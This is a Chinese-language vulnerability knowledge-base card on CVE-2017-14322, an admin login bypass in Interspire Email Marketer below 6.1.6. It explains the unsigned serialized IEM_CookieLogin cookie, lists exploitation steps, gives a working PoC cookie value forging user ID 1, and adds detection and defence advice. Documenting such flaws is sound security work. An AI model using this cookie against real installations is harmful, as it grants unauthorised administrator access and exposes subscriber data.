---
id: web-generic-auth-cookie-interspire-iem-cookielogin-admin-bypass
title: Interspire Email Marketer < 6.1.6 管理员认证绕过（CVE-2017-14322）：伪造 IEM_CookieLogin（base64 的 PHP 序列化数组，user=1）即可登录后台
type: scenario
domain: web
path: web/generic/auth/cookie
technique: interspire-iem-cookielogin-serialized-cookie-admin-bypass
tags:
- php
- cve-2017-14322
- interspire
- email-marketer
- auth-bypass
- cookie
- deserialization
- admin
cve:
- CVE-2017-14322
affected_versions: Interspire Email Marketer < 6.1.6（原文截图：Google 搜索结果中 exploit-db 44513 标题 'Interspire Email Marketer < 6.1.6 - Remote Admin Authentication Bypass'，CVE-2017-14322）
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1441
  verified_at: '2026-12-20T21:40:12+08:00'
  notes: 已对照原文全文与图 09-19 核对：img16/18 响应标题为 Interspire Email Marketer (ULTIMATE Edition)、登录页；img17 Google 搜索结果红框处为 exploit-db 44513 标题 'Interspire Email Marketer < 6.1.6 - Remote Admin Authentication Bypass'、CVE-2017-14322；原文 cookie 值 base64 解码为 a:4:{s:4:"user";s:1:"1";s:4:"time";i:1505477294;s:4:"rand";b:1;s:8:"takemeto";s:9:"index.php";} 与卡一致；img18 POST /bot 注入含 Cookie 的 url_path（host 127.0.0.1:8088）→ img19 后台页显示 'You are logged in as <管理员账号>'。affected_versions 仅见于原文 img17 搜索结果截图中的 exploit-db 标题，已据此改写标注来源。未验证点：未复现产品；cookie 解码后在本地未对真实 IEM 投递。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-interspire-iem-cookielogin-admin-bypass/
draft: false
kb_aliases:
- CVE-2017-14322
- Interspire Email Marketer 认证绕过
- IEM_CookieLogin
- Interspire admin auth bypass
- IEM Cookie 登录绕过
- Interspire Email Marketer < 6.1.6
- IEM_CookieLogin 伪造
---

## 一句话结论

Interspire Email Marketer（IEM）< 6.1.6 把登录态放在 `IEM_CookieLogin` cookie 里：值是 PHP `serialize()` 数组的 base64（字段 `user`/`time`/`rand`/`takemeto`）。服务端直接用它判断身份而不校验签名——把 `user` 设为 `"1"`（首个管理员 ID）自行构造并 base64 后发给 `admin/index.php`，即以管理员身份登录后台（CVE-2017-14322，exploit-db 44513）。

## 原理

- **cookie 结构**：把文中 cookie 值 base64 解码，得到 PHP 序列化数组 `a:4:{s:4:"user";s:1:"1";s:4:"time";i:1505477294;s:4:"rand";b:1;s:8:"takemeto";s:9:"index.php";}`（原样放进 Cookie 时尾部 `=` 可 URL 编码为 `%3D`）。
- **为什么能绕过**：服务端读该 cookie 后 `unserialize`，把 `user` 直接当作当前登录用户 ID；`user` 为 `"1"` 即首个管理员。数组里没有任何签名/HMAC/服务端 session 绑定，字段名与结构固定，所以无需任何账号口令、也无需先拿到一份合法 cookie，凭空构造即可。
- `time`、`rand`、`takemeto` 只影响"记住我"等行为，不参与鉴权（`rand` 为布尔 `b:1`，`takemeto` 是登录后跳转页 `index.php`）。
- 漏洞公开信息：exploit-db 44513 "Interspire Email Marketer < 6.1.6 - Remote Admin Authentication Bypass"，CVE-2017-14322（原文截图显示）。

## 触发条件

- 目标为 Interspire Email Marketer < 6.1.6（含 ULTIMATE Edition 等打包版本，原文后台页显示为 ULTIMATE Edition）。
- 能向目标 `/admin/index.php` 发出带自定义 Cookie 的请求；若目标只能从内网/本机访问，需要先有办法携带该 Cookie（如 URL 请求 bot 的 CRLF 请求头注入，见关联卡）。

## 利用步骤

1. 找到 IEM 后台入口（`/admin/` 会 301 到 `/admin/index.php`，页面为 "Interspire Email Marketer" 登录框）。
2. 生成 cookie 值：`base64('a:4:{s:4:"user";s:1:"1";s:4:"time";i:<任意时间戳>;s:4:"rand";b:1;s:8:"takemeto";s:9:"index.php";}')`。
3. 带 `Cookie: IEM_CookieLogin=<base64>` 请求 `admin/index.php`。
4. 返回后台首页（页面右上显示 "You are logged in as ..."）即成功。

## PoC

```text
Cookie: IEM_CookieLogin=YTo0OntzOjQ6InVzZXIiO3M6MToiMSI7czo0OiJ0aW1lIjtpOjE1MDU0NzcyOTQ7czo0OiJyYW5kIjtiOjE7czo4OiJ0YWtlbWV0byI7czo5OiJpbmRleC5waHAiO30%3D
```

（base64 解码后即上文的 `a:4:{s:4:"user";s:1:"1";...}`。）

## 变体与关联

- 把该 Cookie 通过 URL 请求 bot 的 `url_path` CRLF 注入送进只能本机访问的 IEM：[[web-generic-crlf-url-path-request-line-cookie-header-injection]]。
- 进入后台后同产品的 SQL 注入：[[web-generic-sqli-interspire-dynamiccontenttags-edit-id-union]]。
- 同类"PHP 序列化 Cookie 未签名可伪造"：[[web-generic-auth-cookie-serialized-object-isadmin-forgery]]（改 isAdmin 字段越权）；带签名的序列化 cookie 需泄露密钥才能伪造，见 [[web-generic-auth-cookie-php-serialized-signature-forge]]。

## 检测与防御

- 检测：`IEM_CookieLogin` 的 base64 解码后是 PHP 序列化字符串（`a:4:{s:4:"user"` 特征），且 `user` 为 `1` 或对应不到正常会话；无登录记录却出现后台页面访问；cookie 值里出现异常字段/结构。
- 防御：升级 Interspire Email Marketer 至 6.1.6+（或迁移到维护中的产品）；Cookie 加服务端 HMAC 签名或改用服务端 session 标识；不要把可反序列化的客户端数据直接当身份；WAF 侧对 `IEM_CookieLogin` 值做序列化特征拦截。
